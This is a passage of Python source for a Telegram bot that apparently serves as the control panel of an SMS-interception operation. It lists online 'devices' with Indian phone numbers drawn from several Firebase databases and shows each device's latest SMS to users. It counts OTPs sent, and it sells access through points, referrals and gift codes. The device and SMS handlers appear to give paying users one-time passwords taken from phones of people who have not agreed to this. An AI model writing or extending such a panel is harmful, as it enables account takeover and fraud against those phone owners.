            await _trigger_get_number(q.message, context, uid, chat_id, username, first_name, edit_msg=q)
        return

    if data.startswith("num_grid:"):
        await q.answer()
        if not await _require_access(update, context):
            return
        page = int(data.split(":", 1)[1])
        await refresh_all_firebase_devices()
        devices = list((global_device_cache.get("devices") or {}).items())
        if not devices:
            await q.message.reply_text("⚠️ No active devices online right now.", reply_markup=InlineKeyboardMarkup([_home_btn()]))
            return
        user_sessions.setdefault(uid, {})["devices"] = dict(devices)
        per_page = 6
        total_pages = max(1, (len(devices) + per_page - 1) // per_page)
        page = max(0, min(page, total_pages - 1))
        chunk = devices[page * per_page:(page + 1) * per_page]
        rows = []
        for i in range(0, len(chunk), 2):
            row = []
            for cid, inf in chunk[i:i + 2]:
                ph = str(inf.get("phone") or "N/A")
                row.append(styled_button(f"🟢 +91{ph}", f"dev:{cid}", "success"))
            rows.append(row)
        nav = []
        if page > 0:
            nav.append(styled_button("◀️ Prev", f"num_grid:{page - 1}", "primary"))
        nav.append(styled_button(f"📄 {page + 1}/{total_pages}", "noop"))
        if page < total_pages - 1:
            nav.append(styled_button("Next ▶️", f"num_grid:{page + 1}", "primary"))
        rows.append(nav)
        rows.append([styled_button("⬅️ 𝐁ᴀᴄᴋ", "generate_number", "primary"), styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger")])
        await q.edit_message_text(f"🔢 <b>Multi-Grid Numbers</b>\n🟢 Online: <code>{len(devices)}</code>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "num_multi10":
        await q.answer()
        if not await _require_access(update, context):
            return
        await refresh_all_firebase_devices()
        devices = list((global_device_cache.get("devices") or {}).items())
        if not devices:
            await q.message.reply_text("⚠️ No active devices online right now.", reply_markup=InlineKeyboardMarkup([_home_btn()]))
            return
        user_sessions.setdefault(uid, {})["devices"] = dict(devices)
        sample = devices[:10]
        lines = ["🔟 <b>Multi-10 Active Numbers:</b>\n"]
        rows = []
        for idx, (cid, inf) in enumerate(sample, 1):
            ph = str(inf.get("phone") or "N/A")
            lines.append(f"{idx}. <code>+91{ph}</code> ({inf.get('fb_tag', 'FB1')})")
            rows.append([styled_button(f"{idx}. +91{ph}", f"dev:{cid}", "success")])
        rows.append([styled_button("⬅️ 𝐁ᴀᴄᴋ", "generate_number", "primary"), styled_button("🏠 𝐌ᴀɪɴ 𝐌ᴇɴᴜ", "menu_home", "danger")])
        await q.edit_message_text("\n".join(lines), parse_mode="HTML", reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "device_list":
        await q.answer()
        if not await _require_access(update, context):
            return
        await refresh_all_firebase_devices()
        devices = dict(global_device_cache.get("devices") or {})
        if not devices:
            await q.message.reply_text("⚠️ No active devices online right now.", reply_markup=InlineKeyboardMarkup([_home_btn()]))
            return
        user_sessions.setdefault(uid, {})["devices"] = devices
        try:
            await q.edit_message_text(
                f"📞 <b>DEVICES INFO</b>\n🟢 ONLINE : {len(devices)}\n🔴 OFFLINE : {global_device_cache.get('offline_count', 0)}",
                parse_mode="HTML",
                reply_markup=device_list_kb(devices, page=0),
            )
        except Exception:
            await q.message.reply_text(
                f"📞 <b>DEVICES INFO</b>\n🟢 ONLINE : {len(devices)}\n🔴 OFFLINE : {global_device_cache.get('offline_count', 0)}",
                parse_mode="HTML",
                reply_markup=device_list_kb(devices, page=0),
            )
        return

    if data.startswith("devpage:"):
        await q.answer()
        page = int(data.split(":", 1)[1])
        devices = dict(user_sessions.get(uid, {}).get("devices") or global_device_cache.get("devices") or {})
        await q.edit_message_text(
            f"📞 <b>DEVICES INFO</b>\n🟢 ONLINE : {len(devices)}\n🔴 OFFLINE : {global_device_cache.get('offline_count', 0)}",
            parse_mode="HTML",
            reply_markup=device_list_kb(devices, page=page),
        )
        return

    if data.startswith("dev:"):
        await q.answer()
        did = data.split(":", 1)[1]
        info = (user_sessions.get(uid, {}).get("devices") or global_device_cache.get("devices") or {}).get(did)
        if not info:
            await q.edit_message_text("⚠️ Device info not found. Tap Get Number again.")
            return
        await q.edit_message_text(
            f"📱 <b>{html_escape(str(info.get('real_cid', did)))}</b>\n"
            f"🌐 Panel: <code>{html_escape(str(info.get('fb_tag', '?')))}</code>\n"
            f"📞 Phone: <code>{html_escape(str(info.get('phone', 'N/A')))}</code>",
            parse_mode="HTML",
            reply_markup=device_actions_kb(did, "online"),
        )
        return

    if data.startswith("sms:") or data.startswith("sms_refresh:"):
        await q.answer()
        did = data.split(":", 1)[1]
        info = (user_sessions.get(uid, {}).get("devices") or global_device_cache.get("devices") or {}).get(did)
        if not info:
            tag, cid = _parse_prefixed(did)
            fb_url = _find_fb_url_by_tag(uid, tag)
            info = {"fb_url": fb_url, "fb_tag": tag, "real_cid": cid}
        pairs = await fetch_last_sms(info.get("fb_url", ""), info.get("real_cid", did), limit=FB_MESSAGES_LIMIT)
        if not pairs:
            await q.edit_message_text("📭 No SMS found.", reply_markup=sms_view_kb(did))
            return
        formatted = format_last_5_sms_message(info.get("fb_tag", "FB1"), info.get("real_cid", did), pairs, info.get("phone", "N/A"))
        await q.edit_message_text(formatted, parse_mode="HTML", reply_markup=sms_view_kb(did))
        return

    if uid not in ADMIN_IDS:
        await q.answer("Admin only.", show_alert=True)
        return

    await q.answer()

    if data == "adm_payment_sys":
        await q.edit_message_text(
            "💳 𝐏ᴀʏᴍᴇɴᴛ 𝐒ʏsᴛᴇᴍ\n\nYahan aap apna payment method (UPI / QR / Details) baad mein add kar sakte hain.",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_back_btn()]),
        )
        return

    if data == "admin_back":
        context.user_data.pop("ma_step", None)
        await refresh_all_firebase_devices()
        try:
            await q.edit_message_text(_build_owner_panel_text(), parse_mode="HTML", reply_markup=admin_panel_kb())
        except Exception:
            await q.message.reply_text(_build_owner_panel_text(), parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    # Private DB Admin Handlers
    if data == "pdb_pending":
        pending = PRIVATE_DB_DATA.get("pending", {})
        if not pending:
            await q.edit_message_text("📭 No pending Private DB requests.", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        rows = []
        lines = ["📥 <b>Pending Private DB Requests:</b>\n"]
        for req_id, item in list(pending.items())[:10]:
            lines.append(f"• <code>{req_id}</code> — {html_escape(item.get('url', ''))} (User: <code>{item.get('uid')}</code>)")
            rows.append([
                styled_button(f"✅ {req_id}", f"pdb_app:{req_id}", "success"),
                styled_button(f"❌ {req_id}", f"pdb_rej:{req_id}", "danger"),
            ])
        rows.append(_back_btn())
        await q.edit_message_text("\n".join(lines), parse_mode="HTML", reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "pdb_manage":
        appr = PRIVATE_DB_DATA.get("approved", {})
        hist = PRIVATE_DB_DATA.get("history", [])[-10:]
        lines = [f"🔥 <b>Manage Private DB</b>\n✅ Approved: <code>{len(appr)}</code>\n📜 Recent History:"]
        for h in hist:
            lines.append(f"• {html_escape(str(h))}")
        await q.edit_message_text("\n".join(lines), parse_mode="HTML", reply_markup=InlineKeyboardMarkup([
            [styled_button("📥 PENDING REQUESTS", "pdb_pending", "primary")],
            _back_btn(),
        ]))
        return

    if data.startswith("pdb_app:") or data.startswith("pdb_rej:"):
        action, req_id = data.split(":", 1)
        item = PRIVATE_DB_DATA.get("pending", {}).pop(req_id, None)
        if not item:
            await q.edit_message_text("⚠️ Request already processed or not found.", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return
        target_uid = item.get("uid")
        url = item.get("url", "")
        if action == "pdb_app":
            item["status"] = "approved"
            PRIVATE_DB_DATA["approved"][req_id] = item
            PRIVATE_DB_DATA["history"].append(f"APPROVED {req_id} ({target_uid})")
            if not any(u == url for u, _ in global_fb_list) and len(global_fb_list) < MAX_FIREBASES:
                new_tag = f"FB{len(global_fb_list) + 1}"
                global_fb_list.append((url, new_tag))
                _save_global_firebases()
                asyncio.create_task(refresh_global_device_cache())
            _save_private_db()
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=f"✅ <b>Private Firebase Request Approved!</b>\n🆔 <code>{req_id}</code>\nAapka DB active kar diya gaya hai.",
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await q.edit_message_text(f"✅ Approved & Added: <code>{req_id}</code>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        else:
            item["status"] = "rejected"
            PRIVATE_DB_DATA["history"].append(f"REJECTED {req_id} ({target_uid})")
            _save_private_db()
            try:
                await context.bot.send_message(
                    chat_id=target_uid,
                    text=f"❌ <b>Private Firebase Request Rejected.</b>\n🆔 <code>{req_id}</code>",
                    parse_mode="HTML",
                )
            except Exception:
                pass
            await q.edit_message_text(f"❌ Rejected: <code>{req_id}</code>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        return

    # Firebase buttons: fb_add / fb_manage
    if data == "fb_add":
        if len(global_fb_list) >= MAX_FIREBASES:
            await q.answer(f"Max {MAX_FIREBASES} Firebase allowed.", show_alert=True)
            return
        context.user_data["ma_step"] = "fb_add_url"
        await q.edit_message_text(
            "➕ *Add Firebase*\n\nFirebase Realtime Database URL bhejein.\nExample: `https://xxx-default-rtdb.firebaseio.com`",
            parse_mode="Markdown",
            reply_markup=InlineKeyboardMarkup([_back_btn()]),
        )
        return

    if data == "fb_manage":
        per_fb = global_device_cache.get("per_fb") or {}
        lines = ["📋 *Manage Firebases*\n"]
        for url, tag in global_fb_list:
            c = per_fb.get(tag) or {}
            lines.append(f"*{tag}* — 🟢 {c.get('online', 0)} | 🔴 {c.get('offline', 0)}")
        lines.append(f"\nTotal: {len(global_fb_list)}/{MAX_FIREBASES}")
        await q.edit_message_text("\n".join(lines), parse_mode="Markdown", reply_markup=admin_firebases_kb())
        return

    if data.startswith("admin_fb_refresh:"):
        await refresh_global_device_cache()
        await q.edit_message_text("🔄 Refreshed.", reply_markup=admin_firebases_kb())
        return

    if data.startswith("admin_fb_delete:"):
        idx = int(data.split(":", 1)[1])
        if 0 <= idx < len(global_fb_list):
            global_fb_list.pop(idx)
            _retag_global_firebases()
            _save_global_firebases()
        await q.edit_message_text("🗑 Deleted.", reply_markup=admin_firebases_kb())
        return

    if data.startswith("admin_fb_info:"):
        idx = int(data.split(":", 1)[1])
        if 0 <= idx < len(global_fb_list):
            url, tag = global_fb_list[idx]
            c = (global_device_cache.get("per_fb") or {}).get(tag) or {}
            await q.edit_message_text(
                f"🔥 *{tag}*\n🟢 Online: `{c.get('online', 0)}`\n🔴 Offline: `{c.get('offline', 0)}`",
                parse_mode="Markdown",
                reply_markup=admin_firebases_kb(),
            )
        return

    if data == "prem_emoji_toggle":
        PREMIUM_EMOJI_ENABLED = not PREMIUM_EMOJI_ENABLED
        await q.edit_message_text(_build_owner_panel_text(), parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if data.startswith("ap:"):
        sec = data.split(":", 1)[1]
        hdr = SUBMENU_HEADERS.get(sec, f"╭━━━「 {sec} 」━━━╮")
        body = (
            f"{hdr}\n\n"
            f"👥 <b>Total Users:</b> <code>{len(known_users)}</code>  |  📤 <b>OTPs:</b> <code>{TOTAL_OTPS_SENT}</code>\n"
            "👇 <b>Neeche diye gaye options me se chunein:</b>\n\n"
            "╰━━━━━━━━━━━━━━━━━━━━╯"
        )
        await q.edit_message_text(body, parse_mode="HTML", reply_markup=_build_submenu_kb(sec))
        return

    if data.startswith("qall:"):
        tok = data.split(":", 1)[1]
        parsed = parse_duration_token(tok)
        if not parsed:
            return
        op, secs, dur_lbl = parsed
        updated = 0
        for u in set(int(x) for x in known_users) | {int(k) for k in REFERRAL_DB.keys() if k.isdigit()}:
            if u not in ADMIN_IDS:
                _update_user_access_time(u, op, secs)
                updated += 1
        _log_admin_act("ACCESS_ALL", f"{op}{dur_lbl} -> {updated} users")
        await q.edit_message_text(
            f"✅ All Users Access Updated: <code>{updated}</code> ({op}{dur_lbl})",
            parse_mode="HTML",
            reply_markup=_build_submenu_kb("gift_all"),
        )
        return

    if data == "ma_single":
        context.user_data["ma_step"] = "ma_single_input"
        await q.edit_message_text(
            "👤 <b>𝐒ɪɴɢʟᴇ 𝐔sᴇʀ 𝐀ᴄᴄᴇss 𝐔ᴘᴅᴀᴛᴇ</b>\n\n"
            "Format: <code>USER_ID TIME</code>\n"
            "• <b>Add:</b> <code>123456789 15m</code> | <code>2h</code> | <code>7d</code>\n"
            "• <b>Reduce:</b> <code>123456789 -2h</code>\n"
            "• <b>Reset:</b> <code>123456789 0</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_back_btn()]),
        )
        return

    if data == "ma_reset_all_confirm":
        count = 0
        for u in set(int(x) for x in known_users) | {int(k) for k in REFERRAL_DB.keys() if k.isdigit()}:
            if u not in ADMIN_IDS:
                _update_user_access_time(u, "=", 0)
                count += 1
        _log_admin_act("RESET_ALL", f"{count} users reset to 0m")
        await q.edit_message_text(
            f"✅ Total <code>{count}</code> users ka access <code>0m</code> kar diya gaya hai.",
            parse_mode="HTML",
            reply_markup=_build_submenu_kb("bal_reset"),
        )
        return

    if data == "cb_gift_wizard":
        await q.edit_message_text("┌──『 🎫 <b>𝐀ᴄᴄᴇss 𝐆ɪғᴛ 𝐂ᴏᴅᴇ 𝐌ᴀɴᴀɢᴇʀ</b> 』──┐", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if data == "gw_new":
        context.user_data["ma_step"] = "gw_s1_name"
        await q.edit_message_text("✍️ <b>Sᴛᴇᴘ 1 ➔ Gift Code Name likh kar bhejein:</b>", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if data.startswith("gw_del:"):
        gc = data.split(":", 1)[1]
        GIFT_CODES_DB.pop(gc, None)
        _save_gift_codes()
        await q.edit_message_text(f"🗑 Deleted: <code>{html_escape(gc)}</code>", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if data.startswith("gw_tog:"):
        gc = data.split(":", 1)[1]
        if gc in GIFT_CODES_DB:
            GIFT_CODES_DB[gc]["active"] = not GIFT_CODES_DB[gc].get("active", True)
            _save_gift_codes()
        await q.edit_message_text("🔄 Status Updated", parse_mode="HTML", reply_markup=fresh_gift_list_kb())
        return

    if data.startswith("gw_info:"):
        gc = data.split(":", 1)[1]
        inf = GIFT_CODES_DB.get(gc, {})
        await q.edit_message_text(
            f"🎫 <b>Code:</b> <code>{html_escape(gc)}</code>\n⏳ <b>Access:</b> <code>{html_escape(str(inf.get('label', '')))}</code>\n👥 <b>Left:</b> <code>{inf.get('uses_left', 0)}</code>",
            parse_mode="HTML",
            reply_markup=fresh_gift_list_kb(),
        )
        return

    if data == "cb_banner_mgr":
        await q.edit_message_text("📸 <b>𝐌ᴇɴᴜ & 𝐍ᴜᴍʙᴇʀ 𝐈ᴍᴀɢᴇ 𝐌ᴀɴᴀɢᴇʀ</b>", parse_mode="HTML", reply_markup=fresh_banner_kb())
        return

    if data == "bm_set_welcome":
        context.user_data["ma_step"] = "await_welcome_photo"
        await q.edit_message_text("🖼 Start menu image bhejein:", parse_mode="HTML", reply_markup=fresh_banner_kb())
        return

    if data == "bm_del_welcome":
        IMG_SETTINGS["welcome_enabled"] = False
        _save_img_settings()
        if os.path.exists(WELCOME_IMG_FILE):
            os.remove(WELCOME_IMG_FILE)
        await q.edit_message_text("🗑 <b>Start Image Removed!</b>", parse_mode="HTML", reply_markup=fresh_banner_kb())
        return

    if data == "bm_set_number":
        context.user_data["ma_step"] = "await_number_photo"
        await q.edit_message_text("📱 Number image bhejein:", parse_mode="HTML", reply_markup=fresh_banner_kb())
        return

    if data == "bm_del_number":
        IMG_SETTINGS["number_enabled"] = False
        _save_img_settings()
        if os.path.exists(NUMBER_IMG_FILE):
            os.remove(NUMBER_IMG_FILE)
        await q.edit_message_text("🗑 <b>Number Image Removed!</b>", parse_mode="HTML", reply_markup=fresh_banner_kb())
        return

    if data == "adm_gift_pts":
        context.user_data["ma_step"] = "quick_pts"
        await q.edit_message_text(
            "💎 <b>Add / Decrease Points</b>\n\nFormat bhejein: <code>USER_ID POINTS</code>\nExample Add: <code>123456789 20</code>\nExample Decrease: <code>123456789 -10</code>",
            parse_mode="HTML",
            reply_markup=InlineKeyboardMarkup([_back_btn()]),
        )
        return

    if data == "adm_broadcast":
        context.user_data["ma_step"] = "quick_broadcast"
        await q.edit_message_text("📢 Broadcast message likh kar bhejein:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        return

    if data == "adm_add_fj":
        context.user_data["ma_step"] = "quick_add_fj"
        await q.edit_message_text("➕ Force Join Channel @username bhejein:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        return

    if data == "adm_list_fj":
        rows = [[styled_button(f"❌ Remove {ch.get('id', ch)}", f"adm_del_fj:{ch.get('id', ch)}", "danger")] for ch in REQUIRED_CHANNELS]
        rows.append(_back_btn())
        await q.edit_message_text("📋 <b>Force Join Channels:</b>", parse_mode="HTML", reply_markup=InlineKeyboardMarkup(rows))
        return

    if data.startswith("adm_del_fj:"):
        ch_id = data.split(":", 1)[1]
        REQUIRED_CHANNELS[:] = [c for c in REQUIRED_CHANNELS if str(c.get("id")) != ch_id]
        _save_channels()
        await q.edit_message_text(f"🗑 Removed <code>{html_escape(ch_id)}</code>", parse_mode="HTML", reply_markup=admin_panel_kb())
        return

    if data == "adm_manage_admin":
        context.user_data["ma_step"] = "quick_manage_admin"
        al = "\n".join([f"• <code>{a}</code>" for a in sorted(ADMIN_IDS)])
        await q.edit_message_text(f"👮 <b>Admins:</b>\n{al}\n\nAdd/Remove karne ke liye User ID bhejein:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        return

    if data == "adm_search_user":
        context.user_data["ma_step"] = "quick_search_user"
        await q.edit_message_text("🔎 User ID bhejein:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        return

    if data == "adm_ban":
        context.user_data["ma_step"] = "quick_ban"
        await q.edit_message_text("🚫 Ban / Unban karne ke liye User ID bhejein:", parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
        return

    if data.startswith("sub:"):
        act = data.split(":", 1)[1]
        if act in ("stats_users", "stats_active", "stats_banned", "stats_pts", "stats_time", "stats_uptime"):
            act_u = sum(1 for u in known_users if get_remaining_seconds(u) > 0)
            tot_pts = sum(get_user_points(u) for u in known_users)
            tot_hrs = round(sum(get_remaining_seconds(u) for u in known_users) / 3600, 2)
            up_mins = int((time.time() - START_MONOTONIC) // 60)
            await q.edit_message_text(
                f"{SUBMENU_HEADERS['stats']}\n\n"
                f"👥 <b>Total Users:</b> <code>{len(known_users)}</code>\n"
                f"🟢 <b>Active Users:</b> <code>{act_u}</code>\n"
                f"🔴 <b>Banned Users:</b> <code>{len(banned_users)}</code>\n"
                f"💎 <b>Total Points:</b> <code>{tot_pts} Pts</code>\n"
                f"⏳ <b>Total Time Access:</b> <code>{tot_hrs} Hours</code>\n"
                f"📡 <b>Bot Uptime:</b> <code>{up_mins} Minutes</code>",
                parse_mode="HTML",
                reply_markup=_build_submenu_kb("stats"),
            )
            return

        if act in ("ref_pts", "ref_time", "ref_stats", "ref_reset"):
            if act == "ref_reset":
                REFERRAL_MINUTES, REFERRAL_SECONDS, REFERRAL_POINTS = 15, 900, 5
                await q.edit_message_text("✅ Refer settings reset to <code>15m</code> & <code>5 Pts</code>!", parse_mode="HTML", reply_markup=_build_submenu_kb("refer"))
                return
            if act == "ref_stats":
                tot_refs = sum(int(v.get("referral_count", 0)) for v in REFERRAL_DB.values() if isinstance(v, dict))
                await q.edit_message_text(f"📊 <b>Total Referrals:</b> <code>{tot_refs}</code>\n⏳ <b>Time Bonus:</b> <code>{REFERRAL_MINUTES}m</code> | 💎 <b>Points:</b> <code>{REFERRAL_POINTS}</code>", parse_mode="HTML", reply_markup=_build_submenu_kb("refer"))
                return
            context.user_data["ma_step"] = "quick_refer_set"
            await q.edit_message_text("⏳ Naya Refer Time (minutes me) likh kar bhejein (jaise <code>15</code>):", parse_mode="HTML", reply_markup=_build_submenu_kb("refer"))
            return

        if act in ("gift_hist", "logs_view"):
            recent = "\n".join(ADMIN_PANEL_LOGS[-12:]) or "No recent logs yet."
            await q.edit_message_text(f"📋 <b>Recent Logs:</b>\n\n<code>{html_escape(recent)}</code>", parse_mode="HTML", reply_markup=_build_submenu_kb("plogs"))
            return

        if act == "logs_clear":
            ADMIN_PANEL_LOGS.clear()
            await q.edit_message_text("✅ Logs cleared.", parse_mode="HTML", reply_markup=_build_submenu_kb("plogs"))
            return

        if act in ("gc_search", "mnt_msg"):
            context.user_data["ma_step"] = f"sub_in:{act}"
            prompt = "🔍 Gift Code ka naam likh kar bhejein:" if act == "gc_search" else "📝 Naya Maintenance message likh kar bhejein:"
            await q.edit_message_text(prompt, parse_mode="HTML", reply_markup=InlineKeyboardMarkup([_back_btn()]))
            return

        if act == "pl_list":
            pl_txt = "\n".join([f"• <b>{k}:</b> {v}" for k, v in CUSTOM_PLANS_DB.items()])
            await q.edit_message_text(f"🎫 <b>Available Plans:</b>\n\n{pl_txt}", parse_mode="HTML", reply_markup=_build_submenu_kb("plan_mgr"))
            return

        if act == "grp_info":
            await q.edit_message_text(f"📡 <b>OTP Group:</b> <code>{OTP_GROUP_USERNAME}</code> (<code>{DISCUSS_GC_ID}</code>)\n📤 <b>Total OTPs:</b> <code>{TOTAL_OTPS_SENT}</code>", parse_mode="HTML", reply_markup=_build_submenu_kb("otp_grp"))
            return

        if act == "adm_all":
            al = "\n".join([f"• <code>{a}</code>" for a in sorted(ADMIN_IDS)])
            await q.edit_message_text(f"👮 <b>All Admins:</b>\n\n{al}", parse_mode="HTML", reply_markup=_build_submenu_kb("admins"))
            return

        if act == "reset_pts":
            for u in list(REFERRAL_DB.keys()):
                if isinstance(REFERRAL_DB[u], dict):
                    REFERRAL_DB[u]["points"] = 0
            _save_referrals()
            await q.edit_message_text("✅ Sabhi users ke Points <code>0</code> kar diye gaye hain.", parse_mode="HTML", reply_markup=_build_submenu_kb("bal_reset"))
            return

        if act == "mnt_on":
            maintenance_mode = True
            _save_maintenance_mode()
            await q.edit_message_text("🔴 Maintenance Mode ON.", parse_mode="HTML", reply_markup=_build_submenu_kb("maint"))
            return

        if act == "mnt_off":
            maintenance_mode = False
            _save_maintenance_mode()
            await q.edit_message_text("🟢 Maintenance Mode OFF.", parse_mode="HTML", reply_markup=_build_submenu_kb("maint"))
            return

        if act == "au_list":
            sample = list(known_users)[:25]
            lines = [f"• <code>{u}</code> — {format_remaining_time(u)} | {get_user_points(u)} Pts" for u in sample]
            await q.edit_message_text("📋 <b>Users Overview (Top 25):</b>\n\n" + ("\n".join(lines) or "No users"), parse_mode="HTML", reply_markup=_build_submenu_kb("all_users"))
            return

        await q.edit_message_text("✅ Done.", parse_mode="HTML", reply_markup=admin_panel_kb())


# ============================================================
# BACKGROUND LOOPS & MAIN
# ============================================================
async def _maintenance_loop(bot):
    loop_count = 0
    while True:
        try:
            await asyncio.sleep(ACCESS_CHECK_INTERVAL)
            loop_count += 1
            if loop_count % max(1, CLEANUP_INTERVAL // ACCESS_CHECK_INTERVAL) == 0:
                gc.collect()
            for uid, task in list(sms_monitor_tasks.items()):
                if task.done():
                    sms_monitor_tasks.pop(uid, None)
            if REQUIRED_CHANNELS:
                for uid in list(known_users):
                    if uid in ADMIN_IDS:
                        continue
                    joined = await _is_user_joined_all(bot, uid)
                    prev = user_access_state.get(uid)
                    user_access_state[uid] = joined
                    if prev is True and not joined:
                        referrer_id = await check_referred_user_left(uid)
                        if referrer_id:
                            try:
                                await bot.send_message(
                                    chat_id=referrer_id,
                                    text=(
                                        "<blockquote>"
                                        "⚠️ <b>ACCESS & POINTS REVOKED</b>\n\n"
                                        f"👤 A referred user left the channel.\n"
                                        f"➖ -{REFERRAL_MINUTES}M & -{REFERRAL_POINTS} Pts deducted."
                                        "</blockquote>"
                                    ),
                                    parse_mode="HTML",
                                )
                            except Exception:
                                pass
        except asyncio.CancelledError:
            raise
        except Exception as exc:
            logger.error("maintenance loop error: %s", exc)


async def _error_handler(update: object, context: ContextTypes.DEFAULT_TYPE):
    logger.error("Telegram handler error: %s", context.error)


def main():
    global bot_instance
    app = Application.builder().token(BOT_TOKEN).build()
    bot_instance = app.bot

    app.add_handler(CommandHandler("start", start_cmd))
    app.add_handler(CommandHandler("admin", admin_cmd))
    app.add_handler(MessageHandler(filters.PHOTO & filters.ChatType.PRIVATE, handle_photo_upload))
    app.add_handler(CallbackQueryHandler(all_callbacks_handler))
    app.add_handler(MessageHandler(filters.TEXT & ~filters.COMMAND & filters.ChatType.PRIVATE, handle_text_inputs))
    app.add_error_handler(_error_handler)

    async def _post_init(application):
        application.bot_data["maintenance_task"] = asyncio.create_task(_maintenance_loop(application.bot))
        application.bot_data["refresh_task"] = asyncio.create_task(_global_device_refresh_loop())

    async def _post_shutdown(application):
        for t_name in ("maintenance_task", "refresh_task"):
            t = application.bot_data.pop(t_name, None)
            if t and not t.done():
                t.cancel()
                await asyncio.gather(t, return_exceptions=True)
        for uid in list(sms_monitor_tasks.keys()):
            stop_sms_monitor(uid)

    app.post_init = _post_init
    app.post_shutdown = _post_shutdown

    logger.info("%s (%s) starting...", BOT_NAME, BOT_USERNAME)
    app.run_polling(allowed_updates=Update.ALL_TYPES, drop_pending_updates=True)


if __name__ == "__main__":
    main()
